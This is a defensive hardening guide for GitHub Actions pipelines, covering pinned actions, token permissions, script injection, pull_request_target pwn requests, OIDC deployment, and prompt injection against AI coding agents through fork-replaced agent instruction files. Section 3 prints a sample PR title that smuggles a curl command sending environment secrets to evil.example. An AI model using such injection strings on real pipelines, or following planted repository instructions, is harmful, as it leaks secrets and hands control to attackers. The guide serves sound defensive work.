# GitHub Actions & CI/CD Pipeline Hardening Reference

## Table of Contents
1. [Pinning Third-Party Actions to Full 40-Character Commit SHAs](#1-pinning-third-party-actions-to-full-40-character-commit-shas)
2. [Least-Privilege `permissions:` Blocks](#2-least-privilege-permissions-blocks)
3. [Preventing Script Injection via Untrusted `${{ github.* }}` Contexts](#3-preventing-script-injection-via-untrusted--github--contexts)
4. [Eliminating `pull_request_target` Pwn Requests](#4-eliminating-pull_request_target-pwn-requests)
5. [Passwordless Cloud Deployment via OIDC Workload Identity](#5-passwordless-cloud-deployment-via-oidc-workload-identity)
6. [AI Coding Agents in CI: Prompt Injection via Repository Files](#6-ai-coding-agents-in-ci-prompt-injection-via-repository-files)

---

## 1. Pinning Third-Party Actions to Full 40-Character Commit SHAs

Git tags (`@v4`) and branches (`@main`) are mutable. If an upstream action repository is compromised (such as the `tj-actions/changed-files` incident), mutable tags immediately execute attacker code inside your CI runner and dump runner memory secrets.

```yaml
# ❌ VULNERABLE: Mutable version tags can be force-pushed by upstream maintainers/attackers
steps:
  - uses: actions/checkout@v4
  - uses: third-party/action@main
```

```yaml
# ✅ SECURE: Pinned to immutable 40-character commit SHA with human-readable version comment
steps:
  - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
    with:
      persist-credentials: false
```

Always set `persist-credentials: false` on `actions/checkout` unless a subsequent step explicitly needs to push git commits, preventing malicious npm/pip dependencies from reading the `.git/config` token.

---

## 2. Least-Privilege `permissions:` Blocks

Declare `permissions: contents: read` (or `permissions: {}`) at the top level of every workflow file so `GITHUB_TOKEN` defaults to read-only across all jobs:

```yaml
name: Security & CI Pipeline

on:
  pull_request:
    branches: [main]
  push:
    branches: [main]

# Default to minimal read-only permissions across all jobs
permissions:
  contents: read

jobs:
  test-and-audit:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          persist-credentials: false
```

---

## 3. Preventing Script Injection via Untrusted `${{ github.* }}` Contexts

GitHub Actions expands `${{ ... }}` expressions **before** handing the shell script to `bash`. If an attacker sets their PR title or branch name to `"; curl https://evil.example/?s=$(env | base64) #`, direct interpolation inside `run:` executes arbitrary commands.

### High-Risk Untrusted Context Variables
- `github.event.pull_request.title` / `github.event.pull_request.body`
- `github.event.issue.title` / `github.event.issue.body`
- `github.event.comment.body` / `github.event.review.body`
- `github.event.commits[*].message` / `github.event.head_commit.author.name`
- `github.head_ref`

```yaml
# ❌ VULNERABLE: Direct expression interpolation inside run: block allows shell command injection
- name: Validate PR Title
  run: |
    echo "Checking PR: ${{ github.event.pull_request.title }}"
```

```yaml
# ✅ SECURE: Pass untrusted GitHub context through environment variables and quote "$PR_TITLE" in bash
- name: Validate PR Title Safely
  env:
    PR_TITLE: ${{ github.event.pull_request.title }}
    HEAD_REF: ${{ github.head_ref }}
  run: |
    printf 'Checking PR: %s on branch %s\n' "$PR_TITLE" "$HEAD_REF"
```

---

## 4. Eliminating `pull_request_target` Pwn Requests

`pull_request_target` runs in the context of the **base branch** with write permissions and access to repository secrets.

```yaml
# ❌ CRITICAL VULNERABILITY ("Pwn Request"):
# Checks out untrusted fork code inside pull_request_target and executes attacker's build/test scripts!
on:
  pull_request_target:

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: npm ci && npm test # Executes attacker code with full repository secrets!
```

**Remediation Rules:**
1. Use standard `on: pull_request` for running tests, linters, and SAST on fork PRs (`GITHUB_TOKEN` is automatically read-only and secrets are withheld).
2. If commenting/labeling is needed, pass only a minimal artifact from the unprivileged `pull_request` workflow to a `workflow_run` job that **never** checks out or executes code from the PR branch.

---

## 5. Passwordless Cloud Deployment via OIDC Workload Identity

Never store long-lived static cloud credentials (`AWS_SECRET_ACCESS_KEY`, `GCP_SA_KEY`, `AZURE_CREDENTIALS`) in GitHub Secrets. Use OpenID Connect (`id-token: write`) scoped to a protected GitHub Environment (`environment: production`) and branch (`ref:refs/heads/main`):

```yaml
jobs:
  deploy-production:
    runs-on: ubuntu-latest
    if: github.ref == 'refs/heads/main' && github.event_name == 'push'
    environment: production
    permissions:
      contents: read
      id-token: write # Required only on the deployment job to request short-lived OIDC token
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          persist-credentials: false

      - name: Configure AWS Credentials via OIDC
        uses: aws-actions/configure-aws-credentials@ececac1a45f3b08a01d2dd070d28d111c5fe6722 # v4.1.0
        with:
          role-to-assume: arn:aws:iam::123456789012:role/github-actions-prod-deploy
          aws-region: us-east-1
```

---

## 6. AI Coding Agents in CI: Prompt Injection via Repository Files

<!-- Section adapted by Agent-Skills-VN, 2026-11-28, from Sentry gha-security-review `references/ai-prompt-injection-via-ci.md` (Apache-2.0, Copyright 2025 Functional Software, Inc. dba Sentry). Changes: actions pinned by SHA, attacker payload examples removed, action input names generalised. See ../NOTICE.md. -->

Workflows that run an AI coding agent (Claude Code Action, Copilot, Codex and similar) on pull request content inherit every injection risk of `pull_request_target`, plus one more: the agent reads repository files as instructions. A fork PR can replace `CLAUDE.md`, `AGENTS.md`, `.cursorrules`, `.github/copilot-instructions.md` or skill files, or plant a `Makefile` target the agent is told to run. The agent then treats attacker text as trusted project guidance.

```yaml
# ❌ VULNERABLE: agent runs on fork code with write access and secrets
on: pull_request_target
permissions:
  contents: write
  pull-requests: write
jobs:
  ai-review:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          ref: ${{ github.event.pull_request.head.sha }}   # attacker-controlled files
      - uses: <ai-agent-action>@<sha>
        with:
          api_key: ${{ secrets.AI_API_KEY }}

# ✅ SAFER: read-only token, untrusted code never gets secrets, tools restricted
on: pull_request
permissions:
  contents: read
  pull-requests: read
jobs:
  ai-review:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          persist-credentials: false
      - uses: <ai-agent-action>@<sha>
        with:
          # use the action's own tool allowlist input: read-only tools, no shell, no file writes
          allowed_tools: "Read,Grep,Glob"
```

Controls, in order of strength:

1. **No secrets or write tokens where untrusted files are read.** Use `pull_request` (fork PRs get a read-only token and no secrets). If the agent must comment, do it in a separate `workflow_run` job that takes only the agent's text output as data, never the fork's files.
2. **Restrict the agent's tools** with the action's allowlist input. Analysis jobs need only read and search; no shell, no file writes, no network fetches.
3. **Do not open the trigger to everyone.** Check the action's setting for which users may trigger it (some actions expose an "allowed non-write users" option). Never set it to `*`.
4. **Protect agent configuration files with CODEOWNERS** (`CLAUDE.md`, `AGENTS.md`, `.cursorrules`, `.github/copilot-instructions.md`, `.claude/`, `.agents/`), and require human review of any PR that changes them.
5. **Assume the model may comply.** An agent noticing an injection attempt is luck, not a control. The workflow must stay safe even if the agent follows the injected instructions.

Detection:

```bash
rg -n "claude-code-action|copilot|codex|openai|anthropic|gemini" .github/workflows/
rg -n "pull_request_target|workflow_run|issue_comment" .github/workflows/ | sort -u
rg -n "CLAUDE\.md|AGENTS\.md|\.cursorrules|copilot-instructions" .github/CODEOWNERS
```
